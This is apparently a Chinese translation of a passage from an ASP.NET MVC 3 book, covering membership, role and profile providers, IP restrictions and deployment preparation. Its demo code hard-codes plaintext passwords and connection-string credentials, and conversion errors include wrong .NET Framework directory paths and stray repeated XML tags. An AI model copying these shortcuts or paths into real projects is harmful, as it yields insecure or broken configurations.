> **提示** Visual Studio 创建的默认设置假设你在进行开发的同一台机器上运行 SQL Server Express。如果你更喜欢像 Adam 那样在单独的机器上运行数据库，则应更改连接字符串的`data source`部分。例如，Adam 的数据库服务器名为`TITAN`，因此他将数据源从`data source=.\SQLEXPRESS`更改为`data source=TITAN\SQLEXPRESS`。

### 手动准备 SQL Server

付费版（非 Express 版）的 SQL Server 不支持用户实例数据库，这意味着我们必须提前准备好数据库，以便应用程序能够使用成员资格、角色和配置文件功能。

我们可以使用 ASP.NET SQL Server 安装向导来配置数据库。运行`aspnet_regsql.exe`，该文件位于.NET Framework 目录中（32 位系统为`\Users\yourName\Windows\Microsoft.NET\Framework\v4.0.30319`，64 位系统为`\Users\yourName\Windows\Microsoft.NET\Framework64\v4.0.30319`）。

点击**下一步**跳过欢迎屏幕。在下一个屏幕上选择**为应用程序服务配置 SQL Server**。继续点击**下一步**，直到看到图 22-4 所示的屏幕。

![图片 219](img/index-732_1.png)

*图 22-4. 选择数据库*

输入 SQL Server 的名称（本例中，我们使用的是 Adam 在其开发服务器上运行的 SQL Express 实例）以及连接数据库所需的凭据。将`数据库`保留为`<default>`。这将创建一个名为`aspnetdb`的数据库。

通过点击**下一步**按钮继续完成向导，数据库将被创建并填充数据。记得更改`Web.config`中的连接字符串以反映新的数据库。

清单 22-6 显示了图 22-5 中创建的数据库的连接字符串。

*清单 22-6. 身份验证数据库的连接字符串*

```
<connectionStrings>
  <add name="ApplicationServices"
       connectionString="data Source=TITAN\SQLEXPRESS;
                          Initial Catalog=aspnetdb;
                          Persist Security Info=True;
                          User ID=adam;Password=adam"
       providerName="System.Data.SqlClient" />
</connectionStrings>
```

如果你不确定连接字符串，找出其正确值的最简单方法是打开 Visual Studio 中的**服务器资源管理器**视图，右键单击**数据连接**，然后选择**添加连接**。你可以从新创建的连接的属性中获取连接字符串。你还可以看到已创建的表，如图 22-5 所示。

![图片 220](img/index-733_1.png)

*图 22-5. 为身份验证数据库创建的表*

### 管理成员资格

成员资格 API 包含用于管理已注册用户集的方法：添加和删除用户帐户、重置密码等方法。你可能希望实现自己的基于 Web 的管理 UI（内部调用这些方法），以便站点管理员管理用户帐户数据库。

然而，在某些简单情况下，你可能无需实现任何自定义用户管理 UI，而是使用平台的两个内置管理 UI 之一：*网站管理工具*（WAT）或 IIS 的*.NET 用户*工具。下面我们将解释每种工具的工作原理。

### 使用网站管理工具（WAT）

在开发过程中，我们可以使用 Visual Studio 附带的 WAT 来管理成员资格。WAT 是一个基于 Web 的 UI，可以通过从 Visual Studio 的**项目**菜单中选择**ASP.NET 配置**来启动。主页上的选项之一是**安全**，它会带你进入可用于管理用户和角色的功能，如图 22-6 所示。

![图片 221](img/index-734_1.png)

*图 22-6. 网站管理工具*



### 使用 IIS .NET 用户工具

部署应用程序后，我们可以通过 IIS 的 `.NET Users` 选项来管理应用程序的用户，但这样做需要我们先解决 IIS 管理器工具的一个缺陷。

当我们使用 `.NET Users` 选项时，IIS 管理器工具会读取我们的 `Web.config` 文件，并尝试确保我们使用的成员资格提供程序是可信的。不幸的是，IIS 管理器是基于 .NET 2 编写的，并且尚未更新以支持 ASP.NET 4 中使用的提供程序类。在当前的 IIS 版本中，微软选择直接为使用 .NET 4 的 Web 应用程序禁用 `.NET Users` 选项——这并非最实用的解决方案。

我们可以通过创建一个使用 .NET 2.0 并连接到我们成员资格数据库的简单 IIS 应用程序来解决这个问题。我们将使用与真实应用程序相同的连接字符串，这样通过变通方案所做的更改将在两个应用程序中同时生效。

第一步是在服务器上创建一个空目录，用于存放这个变通方案应用程序。

在我们的服务器上，我们创建了一个名为 `C:\AuthManager` 的目录。接下来，在该目录中创建一个名为 `Web.config` 的文件，并将其内容设置为与清单 22-7 一致。

### 清单 22-7. 用于管理成员资格的 Web.config 文件

```
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <connectionStrings>
    <add name="ApplicationServices" connectionString="data Source=TITAN\SQLEXPRESS;
Initial Catalog=aspnetdb;
Persist Security Info=True;
User ID=adam;Password=adam"
         providerName="System.Data.SqlClient" />
  </connectionStrings>
  <system.web>
    <authentication mode="Forms">
      <forms loginUrl="~/Account/LogOn" timeout="2880" />
    </authentication>
    <membership>
      <providers>
        <remove name="AspNetSqlMembershipProvider"/>
        <add name="AspNetSqlMembershipProvider"
             type="System.Web.Security.SqlMembershipProvider,
             System.Web, Version=2.0.0.0, Culture=neutral,
             PublicKeyToken=b03f5f7f11d50a3a"
             connectionStringName="ApplicationServices"
             applicationName="/"
        />
      </providers>
    </membership>
  </system.web>
</configuration>
```

这是一个精简版的 `Web.config` 文件，包含两个配置节。第一个是成员资格数据库的连接字符串。您应该根据您的环境编辑此内容。第二个区域指定了 .NET 2.0 版本的成员资格提供程序类。您必须注意完全按照我们展示的方式复制它。第二个属性（以粗体显示）是连接字符串的名称。这必须与文件中前面给出的连接字符串名称相匹配。

打开 IIS 管理器，右键单击一个网站，然后选择 **添加应用程序**。将应用程序的名称设置为容易记住的名称（我们使用了 `AuthManager`），并将 **物理路径** 设置为您之前创建的目录，如图 22-7 所示。

![Image 222](img/index-736_1.png)
![Image 223](img/index-736_2.png)

### 图 22-7. 创建变通方案应用程序

创建应用程序时，请确保将其分配给一个使用 .NET Framework 2.0 版本的应用程序池。如图所示，我们将应用程序分配给了 `DefaultAppPool`。

创建应用程序后，在 **IIS 管理器** 窗口的左侧面板中选择它。如果您按照说明操作，应该会看到一个名为 `.NET Users` 的功能，如图 22-8 所示。

### 图 22-8. IIS .NET 用户功能

使用此功能，我们可以管理应用程序的用户，就像我们在开发期间使用 WAT 所做的那样。

### 创建自定义成员资格提供程序

如果内置的成员资格提供程序不适合我们的应用程序，我们可以实现一个自定义的成员资格提供程序。实现自定义提供程序的主要原因之一是使用与应用程序其余部分所使用的架构集成的 SQL Server 架构。

我们通过从抽象的 `MembershipProvider` 类派生来创建自定义成员资格提供程序，如清单 22-8 所示。`MembershipProvider` 类定义了许多方法，但我们只需要实现 `ValidateUser` 方法即可创建一个基本的提供程序。

### 清单 22-8. 一个简单的自定义成员资格提供程序类

```
using System;
using System.Web.Security;
using System.Collections.Generic;

namespace MvcApp.Infrastructure {
    public class SiteMember {
        public string UserName { get; set; }
        public string Password { get; set; }
    }

    public class CustomMembershipProvider : MembershipProvider {
        // 为简单起见，仅使用静态内存集合
        // 在任何实际应用程序中，您需要从数据库获取凭据
        private static List<SiteMember> Members = new List<SiteMember> {
            new SiteMember { UserName = "adam", Password = "secret" },
            new SiteMember { UserName = "steve", Password = "shhhh" }
        };

        public override bool ValidateUser(string username, string password) {
            return Members.Exists(m => m.UserName == username && m.Password == password);
        }

        ... 所有其他方法已省略...
    }
}
```

此提供程序使用静态的用户和密码列表来执行身份验证。实际上，这并不比使用 `Web.config` 文件更好，但就演示自定义提供程序而言，它已经足够了。为了简化此清单，我们省略了除 `ValidateUser` 之外的所有方法，但在除 `ValidateUser` 方法之外的每种情况下，我们都会抛出 `NotImplemented` 异常。

> **提示** 清单 22-8 中的自定义提供程序提供了身份验证支持，但在我们实现其余方法之前，它无法与 IIS `.NET Users` 功能配合使用。即使在那时，我们也必须将提供程序类包含在一个强命名的 .NET 程序集中，将其注册到我们服务器的 GAC 中，并在 `Adminstration.config` 文件中引用它。此时，我们可以执行之前向您展示的变通方案，通过创建一个使用 .NET 2.0 版本的简单应用程序来使 `.NET Users` 功能正常工作。

创建自定义成员资格提供程序后，我们可以将其注册到应用程序的 `Web.config` 中，如清单 22-9 所示。

### 清单 22-9. 在 Web.config 中注册自定义成员资格提供程序

```
<configuration>
  <system.web>
    <authentication mode="Forms">
      <forms loginUrl="~/Account/LogOn" timeout="2880" />
    </authentication>
    <membership defaultProvider="MyMembershipProvider">
      <providers>
        <clear/>
        <add name="MyMembershipProvider"
             type="MvcApp.Infrastructure.CustomMembershipProvider"/>
      </providers>
    </membership>
  </system.web>
</configuration>
```

我们可以使用 `Membership` 类访问该提供程序。例如，清单 22-10 展示了来自 `SportsStore` 项目的 `FormsAuthProvider` 类，已更新为通过 `Membership` 类访问自定义成员资格提供程序。

### 清单 22-10. 使用自定义成员资格提供程序

```
using System.Web.Security;
using SportsStore.WebUI.Infrastructure.Abstract;

namespace SportsStore.WebUI.Infrastructure.Concrete {
    public class FormsAuthProvider : IAuthProvider {
        public bool Authenticate(string username, string password) {
            bool result = Membership.ValidateUser(username, password);
            if (result) {
                FormsAuthentication.SetAuthCookie(username, false);
            }
            return result;
        }
    }
}
```

通过这一项（且简单的）更改，我们的身份验证就使用自定义提供程序来执行了。

### 设置和使用角色



到目前为止，我们已经了解了框架如何管理应用程序的凭据集并验证登录尝试（通过成员资格提供程序），以及它如何跨多个请求跟踪访问者的登录状态（通过表单身份验证）。这两者都是身份验证的方面，这意味着安全地识别某个特定的人是谁。

另一个常见的安全需求是*授权*，这是确定用户在被认证后允许做什么的过程。ASP.NET 使用一种*基于角色的授权*方法，这意味着操作被限制在一组角色上，如果用户被分配了这些角色之一，则允许他们执行该操作。

角色使用唯一的字符串值表示。例如，我们可能选择定义三个角色，如下所示：

- `ApprovedMember`
- `CommentsModerator`
- `SiteAdministrator`

这些只是任意字符串，但当我们的应用程序仅授予`SiteAdministrator`角色中的成员管理员控制台访问权限时，它们就获得了意义。每个角色完全独立于其他角色——没有层次结构——因此成为`SiteAdministrator`并不会自动授予`CommentsModerator`角色，甚至`ApprovedMember`角色。每个角色必须独立分配；一个给定的成员可以持有任意角色组合。就像成员资格一样，ASP.NET 平台期望我们通过其提供程序模型来处理角色，提供一个通用 API（`RoleProvider`基类）和一组可供选择的内置提供程序。当然，我们也可以实现自己的自定义提供程序。

> **提示** 角色通过授权过滤器应用于 MVC 框架应用程序。有关使用角色进行授权的更多详细信息和示例，请参见第 13 章。

### 设置 SqlRoleProvider

`SqlRoleProvider`类是`SqlMembershipProvider`的补充，并使用相同的数据库架构来提供对角色的支持。当我们使用 Internet 应用程序模板创建 MVC 框架项目时，Visual Studio 会自动向`Web.config`文件添加元素以设置`SqlRoleProvider`，如清单 22-11 所示。

**第 22 章 ■ 身份验证与授权**

*清单 22-11. Visual Studio 创建的 SqlRoleProvider 配置*

```xml
<configuration>
  <system.web>
    <roleManager enabled="false">
      <providers>
        <clear/>
        <add name="AspNetSqlRoleProvider"
             type="System.Web.Security.SqlRoleProvider"
             connectionStringName="ApplicationServices"
             applicationName="/" />
        <add name="AspNetWindowsTokenRoleProvider"
             type="System.Web.Security.WindowsTokenRoleProvider"
             applicationName="/" />
      </providers>
    </roleManager>
  </system.web>
</configuration>
```

注册了两个角色提供程序，但默认情况下，两者都未启用。要设置`SqlRoleProvider`，我们必须像这样更改`roleManager`元素：

```xml
<roleManager enabled="true" defaultProvider="AspNetSqlRoleProvider">
```

> **提示** `AspNetSqlRoleProvider`使用与`SqlMembershipProvider`相同的数据库架构，这意味着必须使用我们本章前面展示的技术之一来准备数据库。如果您已经为`SqlMembershipProvider`准备了数据库，则无需重复该过程。

或者，如果我们使用 Windows 身份验证，并且希望用户的角色由其 Windows Active Directory 角色决定，我们可以选择`AspNetWindowsTokenRoleProvider`作为角色提供程序。

### 管理角色

我们可以使用与管理成员相同的技术来管理角色——要么实现我们自己的基于 Web 的管理 UI，要么在开发期间使用 WAT，并在应用程序部署后使用 IIS 管理器的`.NET Users`功能。在后一种情况下，我们仍然需要使用变通方法来使用 IIS 管理器功能，如图 22-9 所示。

![Image 224](img/index-741_1.png)

**第 22 章 ■ 身份验证与授权**



### 图 22-9. 使用 IIS 管理器 .NET 用户工具管理角色

我们需要在变通应用程序的 `Web.config` 文件中添加一些配置元素，以启用对角色提供程序的支持，如下所示：

```xml
<roleManager enabled="true" defaultProvider="AspNetSqlRoleProvider">
  <providers>
    <clear/>
    <add name="AspNetSqlRoleProvider"
         type="System.Web.Security.SqlRoleProvider,
               System.Web, Version=2.0.0.0, Culture=neutral,
               PublicKeyToken=b03f5f7f11d50a3a"
         connectionStringName="ApplicationServices"
         applicationName="/" />
  </providers>
</roleManager>
```

### 创建自定义角色提供程序

我们可以通过从 `RoleProvider` 类派生来创建自定义角色提供程序。清单 22-12 展示了一个使用静态数据的非常简单的实现。

**清单 22-12. 自定义角色提供程序**

```csharp
using System;
using System.Web.Security;

namespace MvcApp.Infrastructure {
  public class CustomRoleProvider : RoleProvider {
    public override string[] GetRolesForUser(string username) {
      if (username == "adam") {
        return new string[] { "CommentsModerator", "SiteAdministrator" };
      } else if (username == "steve") {
        return new string[] { "ApprovedUser", "CommentsModerator" };
      } else {
        return new string[] { };
      }
    }
    // ... 所有其他方法已省略...
  }
}
```

要让一个基本的角色提供程序工作，我们只需要实现 `GetRolesForUser` 方法。在我们的示例中，我们省略了 `RoleProvider` 定义的所有其他方法，但在每个方法中我们只是抛出一个 `NotImplementedException`。在提供程序能够与 WAT 或 IIS `.NET 用户` 功能一起工作之前，必须完整实现这些方法。一旦我们创建了自定义提供程序，就必须在 `Web.config` 中注册它，如清单 22-13 所示。

**清单 22-13. 在 Web.config 中注册自定义角色提供程序**

```xml
<configuration>
  <system.web>
    <authentication mode="Forms">
      <forms loginUrl="~/Account/LogOn" timeout="2880" />
    </authentication>
    <membership defaultProvider="MyMembershipProvider">
      <providers>
        <clear/>
        <add name="MyMembershipProvider"
             type="MvcApp.Infrastructure.CustomMembershipProvider"/>
      </providers>
    </membership>
    <roleManager enabled="true" defaultProvider="MyRoleProvider">
      <providers>
        <clear/>
        <add name="MyRoleProvider"
             type="MvcApp.Infrastructure.CustomRoleProvider"/>
      </providers>
    </roleManager>
  </system.web>
</configuration>
```

### 设置和使用配置文件

`Membership` 跟踪我们的用户，而 `roles` 跟踪他们被允许做什么。如果我们想跟踪其他每个用户的数据，比如“会员积分”、“站点偏好”或“最喜欢的食物”，那么我们可以使用 `profiles`——一个通用的、特定于用户的数据存储，它遵循与成员资格和角色相同的提供程序模式。

对于使用 `SqlMembershipProvider` 和 `SqlRoleProvider` 的小型应用程序来说，这是一个有吸引力的功能，因为配置文件使用相同的数据库架构进行维护。然而，在具有自定义数据库架构和更强领域模型概念的大型应用程序中，您可能会有不同的、更好的基础设施来存储特定于应用程序的每个用户数据。

### 设置 SqlProfileProvider

当我们使用 Internet 应用程序模板创建新的 MVC 项目时，Visual Studio 会在 `Web.config` 中包含用于设置 `SqlProfileProvider` 的元素。这些元素如清单 22-14 所示。正如您所料，当我们使用 `Empty` 模板时，这些元素不会添加到 `Web.config` 中，因为我们必须手动将它们放入。从清单中可以看出，设置 `SqlProfileProvider` 的方法遵循与其他两个提供程序相同的模式。

**清单 22-14. 设置 SqlProfileProvider**

```xml
<configuration>
  <system.web>
    <profile>
      <providers>
        <clear/>
        <add name="AspNetSqlProfileProvider"
             type="System.Web.Profile.SqlProfileProvider"
             connectionStringName="ApplicationServices"
             applicationName="/" />
      </providers>
    </profile>
  </system.web>
</configuration>
```

### 配置、读取和写入配置文件数据

在使用配置文件功能之前，我们必须定义要处理的配置文件数据的结构。我们通过在 `Web.config` 的 `profile` 元素内添加 `properties` 元素来实现这一点，如清单 22-15 所示。

**清单 22-15. 定义配置文件数据的结构**

```xml
<profile>
  <providers>
    <clear/>
    <add name="AspNetSqlProfileProvider"
         type="System.Web.Profile.SqlProfileProvider"
         connectionStringName="ApplicationServices"
         applicationName="/" />
  </providers>
  <properties>
    <add name="Name" type="String"/>
    <group name="Address">
      <add name="Street" type="String"/>
      <add name="City" type="String"/>
      <add name="ZipCode" type="String"/>
      <add name="State" type="String"/>
    </group>
  </properties>
</profile>
```

从清单中可以看出，我们可以定义单个配置文件属性或将相关属性分组在一起。我们在清单中定义的所有属性都是字符串，但配置文件系统支持任何可序列化的 .NET 类型——尽管如果我们使用自定义类型，会付出性能代价，因为 `SqlProfileProvider` 类无法确定从自定义类型创建的对象是否已被修改，并且会在每次修改配置文件时将对象写入数据库。

当使用 ASP.NET Web Forms 时，配置文件数据通过一个代理对象访问，该对象的属性对应于配置文件属性。此功能不适用于 MVC 框架应用程序，但我们可以使用 `HttpContext.Profile` 属性访问配置文件属性，该属性可通过 `Controller` 类获得，如清单 22-16 所示。

**清单 22-16. 读取和写入配置文件属性**

```csharp
public ActionResult Index() {
  ViewBag.Name = HttpContext.Profile["Name"];
  ViewBag.City = HttpContext.Profile.GetProfileGroup("Address")["City"];
  return View();
}

[HttpPost]
public ViewResult Index(string name, string city) {
  HttpContext.Profile["Name"] = name;
  HttpContext.Profile.GetProfileGroup("Address")["City"] = city;
  return View();
}
```

ASP.NET 框架在第一次访问配置文件数据时使用配置文件提供程序加载用户的配置文件属性，并在请求结束时通过提供程序写入任何修改。我们不必显式保存更改；它会自动发生。

### 启用匿名配置文件

默认情况下，配置文件数据仅对经过身份验证的用户可用，如果当前用户尚未登录时我们尝试写入配置文件属性，则会抛出异常。我们可以通过启用对 `匿名配置文件` 的支持来改变这一点，如清单 22-17 所示。

**清单 22-17. 启用对匿名配置文件的支持**

```xml
<configuration>
  <system.web>
    <anonymousIdentification enabled="true"/>
    <profile>
      <providers>
        <clear/>
        <add name="AspNetSqlProfileProvider"
             type="System.Web.Profile.SqlProfileProvider"
             connectionStringName="ApplicationServices"
             applicationName="/" />
      </providers>
      <properties>
        <add name="Name" type="String" allowAnonymous="true" />
        <group name="Address">
          <add name="Street" type="String"/>
          <add name="City" type="String" allowAnonymous="true" />
          <add name="ZipCode" type="String"/>
          <add name="State" type="String"/>
        </group>
      </properties>
    </profile>
  </system.web>
</configuration>
```



当启用匿名识别时，ASP.NET 框架会通过向用户提供一个名为`.ASPXANONYMOUS`的 Cookie 来跟踪匿名用户，该 Cookie 在 10,000 分钟（约 70 天）后过期。我们可以通过将`allowAnonymous`属性设置为`true`来为配置文件属性启用匿名支持；在清单中，我们已为`Name`和`City`属性启用了匿名支持。

## 第 22 章 ■ 身份验证与授权

启用匿名配置文件使得能够为未经身份验证的用户读取和写入配置文件数据，但请注意，每位未经身份验证的访问者都会自动在配置文件数据库中创建一个用户账户。

### 创建自定义配置文件提供程序

我们可以通过派生`ProfileProvider`类来创建自定义配置文件提供程序。除非我们需要通过 WAT 或 IIS 管理器的`.NET Profiles`功能来支持管理，否则我们只需实现`GetPropertyValues()`和`SetPropertyValues()`方法，如清单 22-18 所示。

*清单 22-18. 一个简单的自定义配置文件提供程序*

```
using System;
using System.Collections.Generic;
using System.Configuration;
using System.Linq;
using System.Web.Profile;

namespace MvcApp.Infrastructure {
    public class CustomProfileProvider : ProfileProvider {
        private IDictionary<string, IDictionary<string, object>> data =
            new Dictionary<string, IDictionary<string, object>>();

        public override SettingsPropertyValueCollection GetPropertyValues(
            SettingsContext context, SettingsPropertyCollection collection) {

            SettingsPropertyValueCollection result = new SettingsPropertyValueCollection();
            IDictionary<string, object> userData;
            bool userDataExists
                = data.TryGetValue((string)context["UserName"], out userData);

            foreach (SettingsProperty prop in collection) {
                SettingsPropertyValue spv = new SettingsPropertyValue(prop);
                if (userDataExists) {
                    spv.PropertyValue = userData[prop.Name];
                }
                result.Add(spv);
            }
            return result;
        }

        public override void SetPropertyValues(SettingsContext context,
            SettingsPropertyValueCollection collection) {

            string userName = (string)context["UserName"];
            if (!string.IsNullOrEmpty(userName)) {
                data[userName] = collection
                    .Cast<SettingsPropertyValue>()
                    .ToDictionary(x => x.Name, x => x.PropertyValue);
            }
        }

        // ... 所有其他方法已省略...
    }
}
```

我们的简单提供程序仅将配置文件属性值存储在内存中，并且没有尝试处理线程安全问题，但它确实概述了自定义配置文件提供程序的工作方式。当然，我们需要在`Web.config`中注册该提供程序，如清单 22-19 所示。

*清单 22-19. 注册自定义配置文件提供程序*

```
<configuration>
  <connectionStrings>
    <add name="ApplicationServices"
         connectionString="data Source=TITAN\SQLEXPRESS;
         Initial Catalog=aspnetdb;
         Persist Security Info=True;
         User ID=adam;Password=adam"
         providerName="System.Data.SqlClient" />
  </connectionStrings>

  <system.web>
    <authentication mode="Forms">
      <forms loginUrl="~/Account/LogOn" timeout="2880" />
    </authentication>

    <membership defaultProvider="MyMembershipProvider">
      <providers>
        <clear/>
        <add name="MyMembershipProvider"
             type="MvcApp.Infrastructure.CustomMembershipProvider"/>
      </providers>
    </membership>

    <roleManager enabled="true" defaultProvider="MyRoleProvider">
      <providers>
        <clear/>
        <add name="MyRoleProvider"
             type="MvcApp.Infrastructure.CustomRoleProvider"/>
      </providers>
    </roleManager>

    <profile enabled="true" defaultProvider="MyProfileProvider">
      <providers>
        <clear/>
        <add name="MyProfileProvider"
             type="MvcApp.Infrastructure.CustomProfileProvider" />
      </providers>
      <properties>
        <add name="Name" type="String"/>
        <group name="Address">
          <add name="Street" type="String"/>
        </group>
      </properties>
    </profile>
  </system.web>
</configuration>
```



### 为何不应使用基于 URL 的授权

从历史上看，ASP.NET 一直依赖于将 URL 与应用程序的文件夹结构进行匹配——以至于根据 URL 模式定义授权规则显得非常合理。例如，许多 Web Forms 应用程序会将其所有管理 ASPX 页面放在名为 `/Admin/` 的文件夹中；这意味着我们可以使用基于 URL 的授权，将 `/Admin/*` 的访问权限限制为某些特定角色中的已登录用户。我们还可以设置一个特殊规则，使已注销的访客仍能访问 `/Admin/Login.aspx`。

这种方法对于 MVC 框架应用程序并不适用，因为我们在第 11 章中描述的路由系统打破了 URL 与文件系统之间的显式关联。在 ASP.NET MVC 应用程序中应用授权的正确方式是在控制器中使用 `Authorize` 过滤器（详见第 13 章）。

从技术上讲，如果我们的 MVC 应用程序遵循一致的 URL 约定（例如管理 URL 始终以 `/Admin/` 开头），我们*可以*使用基于 URL 的授权。如果我们使用区域功能并创建了一个名为 `Admin` 的区域，就会产生这种 URL 格式，因此我们*可以*选择以这种方式组织路由，不是吗？这可能会出什么问题呢？

问题出在这里。要使基于 URL 的授权安全可靠，你需要确保没有任何方法能够通过意外且不受限制的 URL 访问敏感控制器。例如，如果你在 `Admin` 区域中有一个 `UserAccountsController`，你可能会期望通过 URL `/Admin/UserAccounts` 访问它，该 URL 会受到前述 URL 授权规则的保护。但在默认路由配置下，同一个控制器也可以通过 URL `/UserAccounts` 访问，而该 URL 则不受保护。

由于很难确保不存在访问敏感控制器的意外途径，我们建议你避免使用基于 URL 的授权，而是直接将适当的 `[Authorize]` 过滤器应用于需要授权的控制器或操作。

### 使用 IP 地址和域名限制访问

本章中我们将探讨的最后一种技术是根据请求来源的 IP 地址或域名来限制对 URL 的访问。

### IP 地址和域名限制的风险

使用此技术时应谨慎——存在许多潜在陷阱。首先，这仍然是基于 URL 的授权，并且仍然不能完美适配 MVC 框架的路由系统。其次，以这种方式限制访问并未考虑用户与应用程序交互的方式。

举个简单的个人例子：亚当今天早上第一件事是在家连接互联网。之后他先后从一家咖啡店、一位朋友家、另一位朋友的办公室连接网络，最后又回到家中。在某些情况下他使用了商业 VPN 服务，但其他时候则是直接连接。如果你认为亚当异常活跃，那你可能没有注意到人们连接和使用互联网应用程序方式的巨大变化。根据用户连接位置进行限制虽然易于设置，但很难做到准确无误。

清单 22-21 演示了使用 IP 地址和域名限制的 `Web.config` 配置。

*清单 22-21：基于请求来源限制访问*

```
<configuration>
  <location path="Home">
    <system.webServer>
      <security>
        <ipSecurity enableReverseDns="true">
          <clear/>
          <add ipAddress="192.188.100.1"/>
          <add ipAddress="169.254.0.0" subnetMask="255.255.0.0"/>
          <add domainName="mydomain.com"/>
          <remove domainName="otherdomain.com"/>
        </ipSecurity>
      </security>
    </system.webServer>
  </location>
</configuration>
```



# 排版后的内容

`</security>`

`</system.webServer>`

`</location>`

`</configuration>`

再次强调，我们通过将 `location` 元素的 `path` 属性值设置为 `Home`，将限制应用于 `~/Home`。

**提示** `location` 的子元素是 `system.Webserver`，而*不是* `system.web`。

我们在 `ipSecurity` 元素内部定义策略。我们可以使用 IP 地址和域名来应用限制，但必须通过将 `enableReverseDns` 设置为 `true` 来显式启用对域名的支持。我们建议在启用域名支持时务必谨慎，因为每次请求都需要进行反向 DNS 查找，这非常耗时，并且会严重限制服务器的吞吐量。

我们使用 `clear` 元素移除所有现有策略，然后使用 `add` 和 `remove` 元素来定义新策略。我们正在定义限制，这意味着 `add` 和 `remove` 的工作方式与你预期的可能相反。`add` 元素添加一条新限制，例如，以下元素：

```
<add ipAddress="192.188.100.1"/>
```

会阻止来自 IP 地址 `192.188.100.1` 的请求被处理，而以下元素：

```
<remove domainName="otherdomain.com"/>
```

则会移除一条限制，从而允许来自 `otherdomain.com` 的请求。正确捕获策略可能比较困难，因此我们建议在生产服务中采用此类限制之前，进行彻底的测试。

### 总结

在本章中，我们了解了如何利用 ASP.NET 框架的功能来管理对 MVC 应用程序的访问，从验证用户身份以建立其身份，到基于角色选择性地限制对应用程序某些部分的访问。ASP.NET 框架的授权和身份验证功能设计得非常周到且经过充分测试，掌握这些功能是所有（除了最简单的 MVC 应用程序之外）应用程序的基本要求。

# 第 23 章 部署

在本章中，我们将展示如何为部署准备应用程序和服务器，并演示三种部署技术。我们还提供了一些关于 IIS 的基础信息，足以让你理解和执行 MVC 应用程序的部署。如果你想了解更多关于 IIS 的信息，我们建议查阅 [www.iis.net](http://www.iis.net) 上提供的详尽文档。

我们建议你在尝试将真实应用程序部署到生产环境之前，先使用测试应用程序和服务器练习部署。与软件开发生命周期的其他方面一样，部署过程也能从测试中受益。我们都有过项目团队因过于仓促且测试不足的部署流程而毁掉正在运行的应用程序的惨痛经历。这并不是说 ASP.NET 的部署功能特别危险——它们并不危险——而是说，任何涉及正在运行且包含真实用户数据的应用程序的操作，都值得仔细思考和规划。

### 为部署准备应用程序

在开始将 MVC 应用程序部署到 IIS 之前，我们将向你展示一些技术，这些技术可用于在应用程序进入生产环境之前检测错误，并在进入生产环境后最大化性能。我们还将展示一些用于简化部署过程的有用功能。

**提示** 当我们谈论部署 SportsStore 应用程序时，我们指的是 `SportsStore.WebUI` 项目。我们不需要单独部署我们创建的另外两个项目。`SportsStore.Domain` 项目的输出已包含在 `WebUI` 项目中，而 `SportsStore.UnitTests` 项目中包含的单元测试在生产环境中是不需要的。

### 在部署前检测视图错误

正如我们在第 15 章中解释的那样，Razor 视图是在需要时由服务器编译的，而不是在 Visual Studio 中执行项目生成时编译的。

通常，检测编译器错误的唯一方法是系统地访问每个操作，以触发每个视图的渲染。这是一种繁琐且并非总是成功的技术，尤其是当根据不同的模型状态渲染不同的视图时。

我们可以启用一个特殊的项目选项，该选项将编译我们的视图并报告任何编译器错误。

要启用此选项，请使用记事本应用程序打开应用程序项目文件（`MyApp.csproj`），并将 `MvcBuildViews` 选项设置为 `true`，如清单 23-1 所示。

*清单 23-1. 启用 MvcBuildViews 选项*

```
...
<PropertyGroup>
  ... 其他设置已省略 ...
  <MvcBuildViews>true</MvcBuildViews>
</PropertyGroup>
...
```

保存更改并返回 Visual Studio，系统将提示你重新加载项目。选择 `Reload`，然后下次编译项目时，视图中的任何编译器错误都将被报告。

**提示** 此技术仅检测编译器错误。它不检测逻辑错误，也不能替代严格的测试制度。

### 配置动态页面编译

部署应用程序时，你应该关注的最重要的 `Web.config` 设置之一是 `compilation`，如清单 2 所示。

*清单 23-2. Web.config 中的编译设置*

```
<configuration>
  <!-- 为清晰起见，其他设置已移除 -->
  <system.web>
    <compilation debug="true" targetFramework="4.0">
      <assemblies>
        <add assembly="System.Web.Abstractions, Version=4.0 ...
      ...
```

正如我们提到的，Razor 视图在运行时被编译成 .NET 类。`Web.config` 中的 `compilation` 设置决定了编译将以 `debug` 模式还是 `release` 模式执行。`debug` 模式旨在用于开发过程，它会导致编译器执行以下操作：

- 省略一些代码优化，以便编译器可以逐行单步执行代码
- 在每次请求视图时编译该视图，而不是一次性编译所有视图
- 禁用请求超时，以便我们可以在调试器中花费很长时间
- 限制浏览器缓存内容的方式

这些功能在开发应用程序时都很有用，但在部署时会妨碍性能。正如你可能想到的，解决方案是将 `debug` 设置的值更改为 `false`，如下所示：

```
<compilation debug="false" targetFramework="4.0">
```

如果我们要将应用程序部署到 IIS 7.x，我们可以使用 IIS 管理器的 .NET 编译工具，该工具会自动覆盖 `Web.config` 设置。为此，请打开 IIS 管理器，导航到服务器的主页，然后双击 `ASP.NET` 部分中的 `.NET Compilation` 项。

确保 `Debug` 设置为 `False`，然后单击 `Apply`，如图 23-1 所示。

*图 23-1. 使用 .NET 编译工具*

### 准备 Bin 部署

我们可以将应用程序部署到任何安装了 ASP.NET 4 的 IIS 服务器，即使*没有*安装 MVC 框架的第 3 版。我们通过执行所谓的 *bin 部署* 来实现这一点，即将 MVC 框架所需的 .NET 程序集作为应用程序的一部分包含在其 `/bin` 文件夹中。

使用 Visual Studio 2010 SP1 或更高版本，只需点击几下即可为 bin 部署准备应用程序。在 `Solution Explorer` 中右键单击项目名称，然后选择 `Add Deployable Dependencies`。在弹出的菜单中，选择 ASP.NET MVC，如图 23-2 所示。最后，单击 OK。

*图 23-2. 将 ASP.NET MVC 添加为可部署依赖项*



Visual Studio 随后会自动向项目中添加一个名为 `_bin_deployableAssemblies` 的新文件夹，其中包含 ASP.NET MVC 3 和 Razor 视图引擎所需的各种程序集。当我们编译应用程序时，这些程序集将被复制到项目文件夹结构的 `bin` 目录中；当我们部署此项目时，这些程序集将被复制到服务器。这意味着，无论服务器全局程序集缓存（GAC）中是否安装了 ASP.NET MVC 3 程序集，我们的应用程序都能成功运行。

### 准备用于转换的 Web.config 文件

在部署应用程序时，我们通常需要更改 `Web.Config` 中的一些配置设置。至少，我们必须更改用于任何数据库的连接字符串，以便连接到生产服务器，而不是用于开发和测试的服务器。Visual Studio 提供了一个有用的功能，允许我们为开发生命周期的不同阶段生成不同版本的 `Web.config`。

> **注意** 仅当我们使用本章后面描述的技术之一部署应用程序时，才会应用 `Web.config` 转换。在 Visual Studio 中执行常规生成时，不会应用这些转换。

